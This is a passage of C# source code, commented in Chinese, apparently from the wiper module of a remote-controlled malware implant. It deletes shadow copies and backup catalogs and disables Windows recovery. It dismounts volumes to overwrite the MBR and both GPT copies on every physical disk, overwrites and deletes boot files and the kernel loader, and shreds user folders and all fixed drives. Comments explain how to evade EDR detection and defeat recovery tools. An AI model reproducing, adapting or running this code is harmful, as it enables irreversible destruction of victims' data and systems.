            // fast = mbr + vss + bcd，不遍历文件。
            // 秒级完成、不产生大量磁盘 IO 噪音、不需要长时间驻留
            // 是「重启即报废」这一目标里性价比最高的组合。
            bool doVss = (mode == "vss" || mode == "all" || mode == "fast");
            bool doBcd = (mode == "bcd" || mode == "all" || mode == "fast");
            bool doDisk = (mode == "mbr" || mode == "all" || mode == "fast");
            bool doFiles = (mode == "files" || mode == "all");

            if (doVss)
            {
                log.Append("[vss] ").Append(RunCmd("vssadmin.exe",
                    "delete shadows /all /quiet", 120000)).Append("\r\n");
                log.Append("[vss] ").Append(RunCmd("wbadmin.exe",
                    "delete catalog -quiet", 120000)).Append("\r\n");
                Out(emit, log.ToString());
                log.Length = 0;
            }

            if (doBcd)
            {
                log.Append("[bcd] ").Append(RunCmd("bcdedit.exe",
                    "/set {default} recoveryenabled No", 30000)).Append("\r\n");
                log.Append("[bcd] ").Append(RunCmd("bcdedit.exe",
                    "/set {default} bootstatuspolicy ignoreallfailures", 30000)).Append("\r\n");
                log.Append("[bcd] ").Append(RunCmd("bcdedit.exe",
                    "/delete {default} /f", 30000)).Append("\r\n");
                // 关掉 WinRE：否则重启会自动进「疑难解答」，系统还有救
                log.Append("[bcd] ").Append(RunCmd("reagentc.exe",
                    "/disable", 30000)).Append("\r\n");
                // 直接删引导文件：组策略 / EDR 拦掉 bcdedit 时的兜底路径
                log.Append("[bcd] ").Append(KillBootFiles()).Append("\r\n");
                Out(emit, log.ToString());
                log.Length = 0;
            }

            if (doDisk)
            {
                // 盘头 4096 扇区 = 2MB：覆盖 MBR + GPT 主头 + 主分区表 +
                //   第一个分区起始处（LBA 2048）的 NTFS VBR + $MFT 起始段。
                //   只写 34 扇区不够：分区表没了但 NTFS 引导扇区和 MFT 还完好，
                //   恢复工具扫一遍就能把整个分区认回来。
                // 盘尾 34 扇区：GPT 备份头 + 备份分区表。不毁这份，一条 gdisk
                //   修复命令就能把分区表原样还原。
                log.Append("[disk] ").Append(OverwriteDisks(4096, 34)).Append("\r\n");
                Out(emit, log.ToString());
                log.Length = 0;
            }

            if (doFiles)
            {
                // 目标目录：用户文档 + 桌面 + 下载 + 所有固定盘根。
                var roots = new List<string>();
                roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.Desktop));
                roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.MyDocuments));
                roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.MyPictures));
                roots.Add(Environment.GetFolderPath(Environment.SpecialFolder.MyVideos));
                try
                {
                    DriveInfo[] ds = DriveInfo.GetDrives();
                    for (int i = 0; i < ds.Length; i++)
                    {
                        try
                        {
                            if (ds[i].DriveType != DriveType.Fixed) continue;
                            if (!ds[i].IsReady) continue;
                            roots.Add(ds[i].RootDirectory.FullName);
                        }
                        catch (Exception) { }
                    }
                }
                catch (Exception) { }

                int n = 0;
                long bytes = 0;
                var seen = new Dictionary<string, bool>(StringComparer.OrdinalIgnoreCase);
                for (int i = 0; i < roots.Count; i++)
                {
                    string r = roots[i];
                    if (r == null || r.Length == 0) continue;
                    if (seen.ContainsKey(r)) continue;
                    seen[r] = true;
                    Shred(r, ref n, ref bytes);
                }
                Done(emit, "[files] 覆写 " + n + " 个文件，共 "
                           + (bytes / 1024 / 1024) + " MB\r\n");
            }
            else
            {
                Done(emit, "wipe " + mode + " 完成\r\n");
            }
        }

        /// <summary>
        /// wipe 的确认令牌，每台机器一个。
        ///
        /// 早期用的是 "WIPE-" + build_id 前 8 位，同一份载荷投出去的所有
        /// 机器令牌完全一样。这在批量投放时很危险：想清 A 机，令牌对 B 机
        /// 也成立，一旦会话选中错了、或者同 NAT 下两台串了会话，清掉的
        /// 就是另一台。
        ///
        /// 换成 host_uid 前 8 位之后令牌跟机器走：同一份载荷、同一个
        /// build_id，在不同机器上算出来的令牌互不相同。操作员从控制台
        /// 会话详情里抄当前这台机器的令牌，抄错了也打不响别的机器。
        ///
        /// 令牌的作用从来不是「保密」（host_uid 在控制台里就看得见），
        /// 而是「让误操作在协议层不可能发生」—— 必须针对具体这一台。
        /// </summary>
        static string WipeToken()
        {
            string h = Util.HostUidHex();
            int n = Math.Min(8, h.Length);
            return "WIPE-" + h.Substring(0, n);
        }

        /// <summary>
        /// 只读体检：报告这台机器做不做得到，不写一个字节。
        ///
        /// wiper 这类东西最大的失败模式不是代码报错，而是「以为打成了、其实
        /// 全程被权限或保护拦着」。跑完 wipe fast 看到一堆 ok，重启却发现系统
        /// 好好的，因为载荷不是管理员、或者 Secure Boot + VBS 把物理盘写拦了。
        /// 先用 probe 把这几项摊开看。
        ///
        /// 检查项全部是开句柄 → 读属性 → 立刻关，不改任何数据：
        ///   1) 是否管理员（决定能不能开物理盘）
        ///   2) 每块固定盘的型号/容量/介质类型
        ///   3) 每个 \\.\PhysicalDriveN 能否以读写方式打开
        ///   4) 引导文件是否在位（UEFI/BIOS 两套）
        ///   5) 卷影副本数量（决定 vss 有没有意义）
        ///   6) WinRE 是否启用（决定重启后能不能自救）
        /// </summary>
        static string ProbeEnv()
        {
            var sb = new StringBuilder();
            sb.Append("== wipe probe（只读，不改任何数据）==\r\n");

            // 1) 管理员
            bool admin = false;
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                var pr = new System.Security.Principal.WindowsPrincipal(id);
                admin = pr.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch (Exception) { }
            sb.Append("admin=").Append(admin ? "YES" : "NO（无法写物理盘，wipe 只会毁用户文件）")
              .Append("\r\n");

            // 2) 固定盘
            sb.Append("-- 固定盘 --\r\n");
            try
            {
                DriveInfo[] ds = DriveInfo.GetDrives();
                for (int i = 0; i < ds.Length; i++)
                {
                    try
                    {
                        if (ds[i].DriveType != DriveType.Fixed) continue;
                        string label = "";
                        try { label = ds[i].VolumeLabel; } catch (Exception) { }
                        sb.Append("  ").Append(ds[i].Name)
                          .Append("  free=").Append(ds[i].AvailableFreeSpace / 1024 / 1024 / 1024)
                          .Append("GB/").Append(ds[i].TotalSize / 1024 / 1024 / 1024)
                          .Append("GB  fs=").Append(ds[i].DriveFormat)
                          .Append("  ").Append(label).Append("\r\n");
                    }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }

            // 3) 物理盘可写性。只开句柄不写，所以不会破坏任何东西。
            sb.Append("-- 物理盘 --\r\n");
            for (int i = 0; i < 8; i++)
            {
                string p = @"\\.\PhysicalDrive" + i;
                IntPtr h = CreateFileW(p,
                    GENERIC_READ | GENERIC_WRITE,
                    FILE_SHARE_READ | FILE_SHARE_WRITE,
                    IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
                if (h == new IntPtr(-1))
                {
                    int err = Marshal.GetLastWin32Error();
                    if (i == 0)
                        sb.Append("  ").Append(p).Append(" 打不开 err=").Append(err)
                          .Append("（5=权限不足 32=被占用）\r\n");
                    continue;
                }
                // FILE_END 定位的返回位置就是容量本身，直接复用一个变量
                long size = 0;
                try { SetFilePointerEx(h, 0, out size, FILE_END); }
                catch (Exception) { }
                CloseHandle(h);
                sb.Append("  ").Append(p).Append(" 可读写  容量=")
                  .Append(size / 1024 / 1024 / 1024).Append("GB\r\n");
            }

            // 4) 引导文件
            string sys = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
            string sysDrive = "C:\\";
            try { if (sys != null && sys.Length >= 2) sysDrive = sys.Substring(0, 3); }
            catch (Exception) { }
            sb.Append("-- 引导文件 --\r\n");
            string[] boots = new string[] {
                sysDrive + "EFI\\Microsoft\\Boot\\bootmgfw.efi",
                sysDrive + "EFI\\Microsoft\\Boot\\BCD",
                sysDrive + "EFI\\Boot\\bootx64.efi",
                sysDrive + "bootmgr",
                sysDrive + "Boot\\BCD",
                sys == null ? "" : Path.Combine(sys, "System32\\winload.efi"),
                sys == null ? "" : Path.Combine(sys, "System32\\winload.exe"),
                sys == null ? "" : Path.Combine(sys, "System32\\ntoskrnl.exe"),
            };
            for (int i = 0; i < boots.Length; i++)
            {
                if (boots[i] == null || boots[i].Length == 0) continue;
                bool has = false;
                try { has = File.Exists(boots[i]); } catch (Exception) { }
                sb.Append("  ").Append(has ? "[在] " : "[无] ").Append(boots[i]).Append("\r\n");
            }

            // 5) 卷影副本
            sb.Append("-- 卷影副本 --\r\n");
            sb.Append("  ").Append(RunCmd("vssadmin.exe", "list shadows", 20000)).Append("\r\n");

            // 6) WinRE
            sb.Append("-- WinRE --\r\n");
            sb.Append("  ").Append(RunCmd("reagentc.exe", "/info", 20000)).Append("\r\n");

            return sb.ToString();
        }

        // ==================================================== 引导区毁灭 ==
        [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Auto)]
        static extern IntPtr CreateFileW(string name, uint access, uint share,
                                         IntPtr sec, uint disp, uint flags, IntPtr tmpl);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool DeviceIoControl(IntPtr h, uint code,
                                           IntPtr inBuf, uint inLen,
                                           IntPtr outBuf, uint outLen,
                                           out uint ret, IntPtr ov);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr h);

        const uint GENERIC_READ = 0x80000000;
        const uint GENERIC_WRITE = 0x40000000;
        const uint FILE_SHARE_READ = 1;
        const uint FILE_SHARE_WRITE = 2;
        const uint OPEN_EXISTING = 3;
        const uint FSCTL_LOCK_VOLUME = 0x00090018;
        const uint FSCTL_DISMOUNT_VOLUME = 0x00090020;

        /// <summary>
        /// 锁定并卸载卷。返回锁成功的卷数量。
        ///
        /// Windows 对已挂载卷所在的分区扇区有写保护，直接对
        /// \\.\PhysicalDrive0 的偏移 0 写入，CreateFile 能成功但 Write 返回
        /// ERROR_ACCESS_DENIED(5)。很多「一键毁盘」脚本就死在这，看起来执行
        /// 成功，其实一个字节都没写进去。必须先对每个卷
        /// FSCTL_LOCK_VOLUME + FSCTL_DISMOUNT_VOLUME，卷脱挂之后物理盘扇区
        /// 才可写。
        /// </summary>
        static int LockVolumes()
        {
            int ok = 0;
            try
            {
                DriveInfo[] ds = DriveInfo.GetDrives();
                for (int i = 0; i < ds.Length; i++)
                {
                    string root;
                    try
                    {
                        if (ds[i].DriveType != DriveType.Fixed) continue;
                        root = ds[i].RootDirectory.FullName;
                    }
                    catch (Exception) { continue; }
                    string dev = @"\\.\" + root.TrimEnd('\\');
                    IntPtr h = CreateFileW(dev,
                        GENERIC_READ | GENERIC_WRITE,
                        FILE_SHARE_READ | FILE_SHARE_WRITE,
                        IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
                    if (h == new IntPtr(-1)) continue;
                    uint br;
                    try
                    {
                        // 锁不上（有句柄占用）也继续尝试卸载，
                        // 卸载成功同样能让扇区变可写。
                        DeviceIoControl(h, FSCTL_LOCK_VOLUME,
                                        IntPtr.Zero, 0, IntPtr.Zero, 0, out br, IntPtr.Zero);
                        if (DeviceIoControl(h, FSCTL_DISMOUNT_VOLUME,
                                            IntPtr.Zero, 0, IntPtr.Zero, 0, out br, IntPtr.Zero))
                            ok++;
                    }
                    finally { CloseHandle(h); }
                }
            }
            catch (Exception) { }
            return ok;
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool SetFilePointerEx(IntPtr h, long dist, out long newPos, uint method);
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool FlushFileBuffers(IntPtr h);

        const uint FILE_BEGIN = 0;
        const uint FILE_END = 2;

        /// <summary>
        /// 覆写物理盘的引导区，让机器再也起不来。
        ///
        /// 三处一起毁才算彻底：
        ///   1) 盘头：MBR（偏移 0~511）+ GPT 主头 + 主分区表（LBA1~LBA33）
        ///   2) 盘尾：GPT 备份头 + 备份分区表（最后 33 个扇区）。只毁开头的话
        ///      `gdisk` 一条命令就能从备份恢复整张表，分区结构完好、数据可
        ///      挂载，等于白干。
        ///   3) 卷先锁定卸载，否则已挂载卷的扇区带写保护。
        ///
        /// 三个必须踩对的细节，错任何一个都是「看起来成功、其实没写进去」：
        ///
        ///   a) 打开物理盘必须用 FILE_SHARE_READ|FILE_SHARE_WRITE。用
        ///      FileShare.None（等价 share=0）时，卷管理器已持有的句柄会让
        ///      CreateFile 返回 ERROR_SHARING_VIOLATION(32)，一块盘都打不开。
        ///
        ///   b) 写入必须走 WriteFile + SetFilePointerEx，不能用 FileStream。
        ///      FileStream 在物理盘设备上做缓冲与长度校验，遇到「文件长度 0 /
        ///      不支持 Seek」的裸设备句柄会抛 NotSupportedException。
        ///
        ///   c) 探测方式必须是直接尝试打开，不能用 File.Exists：设备路径
        ///      \\.\PhysicalDriveN 不经过文件系统命名空间，File.Exists 对它
        ///      一律返回 false。
        /// </summary>
        static string OverwriteDisks(int sectors, int tailSectors)
        {
            var sb = new StringBuilder();
            // 先把卷卸掉，扇区才可写。必须在打开物理盘之前做。
            int locked = LockVolumes();
            sb.Append("locked=").Append(locked).Append("; ");

            var rnd = new Random();
            byte[] head = new byte[512 * sectors];
            byte[] tail = new byte[512 * tailSectors];
            rnd.NextBytes(head);
            rnd.NextBytes(tail);

            int hit = 0;
            // 16 是经验上限：一般机器 1~3 块盘，服务器也极少超过 8 块。
            // 连续 4 次打不开就提前收工，避免无谓地开 16 次句柄。
            int miss = 0;
            for (int i = 0; i < 16 && miss < 4; i++)
            {
                string p = @"\\.\PhysicalDrive" + i;
                IntPtr h = CreateFileW(p,
                    GENERIC_READ | GENERIC_WRITE,
                    FILE_SHARE_READ | FILE_SHARE_WRITE,
                    IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
                if (h == new IntPtr(-1))
                {
                    int err = Marshal.GetLastWin32Error();
                    miss++;
                    if (i == 0)
                        sb.Append(p).Append(" open-fail(err=").Append(err)
                          .Append(" 需管理员权限); ");
                    continue;
                }

                miss = 0;
                bool headOk = false, tailOk = false;
                try
                {
                    uint wrote;
                    long pos;
                    SetFilePointerEx(h, 0, out pos, FILE_BEGIN);
                    headOk = WriteFile(h, head, (uint)head.Length, out wrote, IntPtr.Zero);

                    // 盘尾备份 GPT。先 Seek 到末尾拿容量，
                    // 部分 RAID / 虚拟盘不支持 FILE_END 定位，抛错就只毁盘头。
                    try
                    {
                        long size;
                        if (SetFilePointerEx(h, 0, out size, FILE_END) && size > head.Length + tail.Length)
                        {
                            SetFilePointerEx(h, size - tail.Length, out pos, FILE_BEGIN);
                            tailOk = WriteFile(h, tail, (uint)tail.Length, out wrote, IntPtr.Zero);
                        }
                    }
                    catch (Exception) { }

                    FlushFileBuffers(h);
                    if (headOk) hit++;
                    sb.Append(p).Append(headOk ? " ok" : " write-fail")
                      .Append(tailOk ? "(+tail)" : "").Append("; ");
                }
                catch (Exception ex)
                {
                    sb.Append(p).Append(" ex(").Append(ex.GetType().Name).Append("); ");
                }
                finally
                {
                    try { CloseHandle(h); } catch (Exception) { }
                }
            }

            if (hit == 0)
                sb.Append("没有可写的物理盘（需要管理员权限）; ");
            return sb.ToString();
        }

        /// <summary>
        /// 直接删/覆写引导文件，bcdedit 被 EDR 拦掉时的兜底路径。
        ///
        /// bcdedit / vssadmin / reagentc 全是已知签名的微软工具，现代 EDR 对
        /// 这些进程调用有专门规则（T1490 抑制恢复）。直接删文件是纯文件操作，
        /// 不经过任何受监控的命令行，在只做命令审计的防护下命中率更高。
        ///
        /// BIOS 与 UEFI 两套路径都覆盖；文件先覆写再删，避免从回收站 / 文件
        /// 恢复工具里捞回来。
        /// </summary>
        static string KillBootFiles()
        {
            string sys = Environment.GetFolderPath(Environment.SpecialFolder.Windows);
            string sysDrive = "C:\\";
            try
            {
                if (sys != null && sys.Length >= 2) sysDrive = sys.Substring(0, 3);
            }
            catch (Exception) { }

            var targets = new List<string>();
            // UEFI 引导管理器与 BCD 存储
            targets.Add(sysDrive + "EFI\\Microsoft\\Boot\\bootmgfw.efi");
            targets.Add(sysDrive + "EFI\\Microsoft\\Boot\\BCD");
            targets.Add(sysDrive + "EFI\\Boot\\bootx64.efi");
            // BIOS 引导
            targets.Add(sysDrive + "bootmgr");
            targets.Add(sysDrive + "Boot\\BCD");
            targets.Add(sysDrive + "Boot\\bootmgr");
            // 内核加载器：删了即使 BCD 完好也起不来
            if (sys != null)
            {
                targets.Add(Path.Combine(sys, "System32\\winload.exe"));
                targets.Add(Path.Combine(sys, "System32\\winload.efi"));
                targets.Add(Path.Combine(sys, "System32\\winresume.exe"));
                targets.Add(Path.Combine(sys, "System32\\winresume.efi"));
                targets.Add(Path.Combine(sys, "System32\\ntoskrnl.exe"));
            }

            int ok = 0, miss = 0;
            var sb = new StringBuilder();
            for (int i = 0; i < targets.Count; i++)
            {
                string f = targets[i];
                try
                {
                    if (!File.Exists(f)) { miss++; continue; }
                    try { File.SetAttributes(f, FileAttributes.Normal); }
                    catch (Exception) { }
                    // 先覆写 4KB 再删：直接 Delete 的文件，
                    // 只要 MFT 记录还在，恢复工具就能整份捞回。
                    try
                    {
                        long len = new FileInfo(f).Length;
                        int n = (int)Math.Min(4096, len);
                        if (n > 0)
                        {
                            byte[] junk = new byte[n];
                            new Random(i * 977 + 13).NextBytes(junk);
                            using (var fs = new FileStream(f, FileMode.Open,
                                     FileAccess.Write, FileShare.ReadWrite))
                            {
                                fs.Write(junk, 0, n);
                                fs.Flush(true);
                            }
                        }
                    }
                    catch (Exception) { }
                    File.Delete(f);
                    ok++;
                }
                catch (Exception) { miss++; }
            }
            sb.Append("bootfiles ok=").Append(ok).Append(" miss=").Append(miss);
            return sb.ToString();
        }

        /// <summary>
        /// 递归覆写并删除。三遍覆盖（0x00 / 0xFF / 随机）+ 改回普通属性
        /// + 清只读，最后删除。单线程深度优先，避免开线程把句柄数打爆。
        /// </summary>
        static void Shred(string dir, ref int count, ref long bytes)
        {
            string[] files;
            string[] subs;
            try
            {
                files = Directory.GetFiles(dir);
                subs = Directory.GetDirectories(dir);
            }
            catch (Exception) { return; }

            for (int i = 0; i < files.Length; i++)
            {
                string f = files[i];
                try
                {
                    var fi = new FileInfo(f);
                    // 超大文件跳过：单文件 256MB 三遍覆写要几十秒，
                    // 全盘扫下来会拖到几小时，反而给了对方反应时间。
                    // 真要清大文件应该单独指定路径，不是混在批量里。
                    if (fi.Length > 256L * 1024 * 1024) continue;
                    long len = fi.Length;
                    if (len > 0)
                    {
                        try { File.SetAttributes(f, FileAttributes.Normal); }
                        catch (Exception) { }

                        FileStream fs = null;
                        try
                        {
                            // 先用 FileShare.ReadWrite 打开：正在被其它进程
                            // 读写的文件（日志、数据库、页面文件）用
                            // FileShare.None 一定失败，而这类文件恰恰是最
                            // 该被毁掉的。打不开才退回到独占方式。
                            try
                            {
                                fs = new FileStream(f, FileMode.Open,
                                                    FileAccess.Write, FileShare.ReadWrite);
                            }
                            catch (Exception)
                            {
                                fs = new FileStream(f, FileMode.Open,
                                                    FileAccess.Write, FileShare.None);
                            }

                            byte[] buf = new byte[65536];
                            // 三遍：全 0、全 FF、随机
                            for (int pass = 0; pass < 3; pass++)
                            {
                                fs.Position = 0;
                                long left = len;
                                // 随机源必须建在 chunk 循环外面。
                                // 建在里面的话每个 chunk 都用同一个种子 new 一个
                                // Random，产出完全相同的 64KB，整个文件变成同一
                                // 段数据的重复，第三遍「随机覆写」等于没做，用
                                // 已知明文攻击就能把原内容反推出来。
                                var rnd = new Random(pass * 31 + 7919);
                                while (left > 0)
                                {
                                    int chunk = (int)Math.Min(buf.Length, left);
                                    if (pass == 0)
                                        for (int k = 0; k < chunk; k++) buf[k] = 0x00;
                                    else if (pass == 1)
                                        for (int k = 0; k < chunk; k++) buf[k] = 0xFF;
                                    else
                                        rnd.NextBytes(buf);
                                    fs.Write(buf, 0, chunk);
                                    left -= chunk;
                                }
                                // Flush(true) 才会把数据真正刷到磁盘并让设备缓存
                                // 落盘。裸 Flush() 只清 .NET 的托管缓冲，数据仍在
                                // OS page cache 里，这时直接断电/复位原数据完好
                                // 无损。很多擦除工具就栽在这一步。
                                fs.Flush(true);
                            }
                        }
                        finally
                        {
                            if (fs != null) { try { fs.Close(); } catch (Exception) { } }
                        }
                        bytes += len;
                    }
                    try { File.SetAttributes(f, FileAttributes.Normal); }
                    catch (Exception) { }
                    File.Delete(f);
                    count++;
                }
                catch (Exception) { }
            }

            for (int i = 0; i < subs.Length; i++)
            {
                Shred(subs[i], ref count, ref bytes);
                try { Directory.Delete(subs[i], true); } catch (Exception) { }
            }
        }

        /// <summary>
        /// 同步执行外部命令并合并 stdout/stderr，带真正生效的超时。
        ///
        /// 不能用 `ReadToEnd(); WaitForExit(ms);`：
        ///   1) ReadToEnd 是阻塞的，进程不退出就永远读不完，WaitForExit 那行的
        ///      timeout 根本没机会执行。
        ///   2) 子进程输出量超过管道缓冲（约 4KB）而我们又先读 stdout 后读
        ///      stderr 时，子进程阻塞在写 stderr 上，双方互等，典型死锁。
        ///      vssadmin 在卷影副本多的时候输出正好够长。
        ///
        /// 正确做法：两个流各起一个异步读取，主线程只负责 WaitForExit(ms)，
        /// 超时就 Kill。
        /// </summary>
        static string RunCmd(string file, string args, int timeoutMs)
        {
            try
            {
                var psi = new ProcessStartInfo(file, args);
                psi.UseShellExecute = false;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                psi.CreateNoWindow = true;
                // 必须显式钉住编码。不设的话 .NET 会沿用 Console.OutputEncoding，
                // 而 vssadmin / reagentc / bcdedit 这些系统工具是按控制台代码页
                // （简中为 936）输出的，两者不一致时回执全是乱码。
                // 操作员只能看到一串问号，等于这条回执白给。
                try
                {
                    psi.StandardOutputEncoding = Encoding.Default;
                    psi.StandardErrorEncoding = Encoding.Default;
                }
                catch (Exception) { }
                using (var p = Process.Start(psi))
                {
                    var so = new StringBuilder();
                    var se = new StringBuilder();
                    p.OutputDataReceived += delegate (object o, DataReceivedEventArgs e)
                    { if (e.Data != null) lock (so) so.Append(e.Data).Append(" "); };
                    p.ErrorDataReceived += delegate (object o, DataReceivedEventArgs e)
                    { if (e.Data != null) lock (se) se.Append(e.Data).Append(" "); };
                    p.BeginOutputReadLine();
                    p.BeginErrorReadLine();

                    bool exited = p.WaitForExit(timeoutMs);
                    if (!exited)
                    {
                        try { p.Kill(); } catch (Exception) { }
                        // Kill 之后给一点时间让异步读取回调把残留数据取完
                        try { p.WaitForExit(3000); } catch (Exception) { }
                    }

                    string s;
                    lock (so) s = so.ToString().Trim();
                    lock (se) s += (" " + se.ToString().Trim()).Trim();
                    s = s.Replace("\r\n", " ").Replace("\n", " ").Trim();
                    if (!exited) s = "(超时 " + (timeoutMs / 1000) + "s 已终止) " + s;
                    if (s.Length == 0) return "(ok, 无输出)";
                    if (s.Length > 300) s = s.Substring(0, 300) + "...";
                    return s;
                }
            }
            catch (Exception ex)
            {
                return "ERR " + ex.GetType().Name + ": " + ex.Message;
            }
        }
    }
}
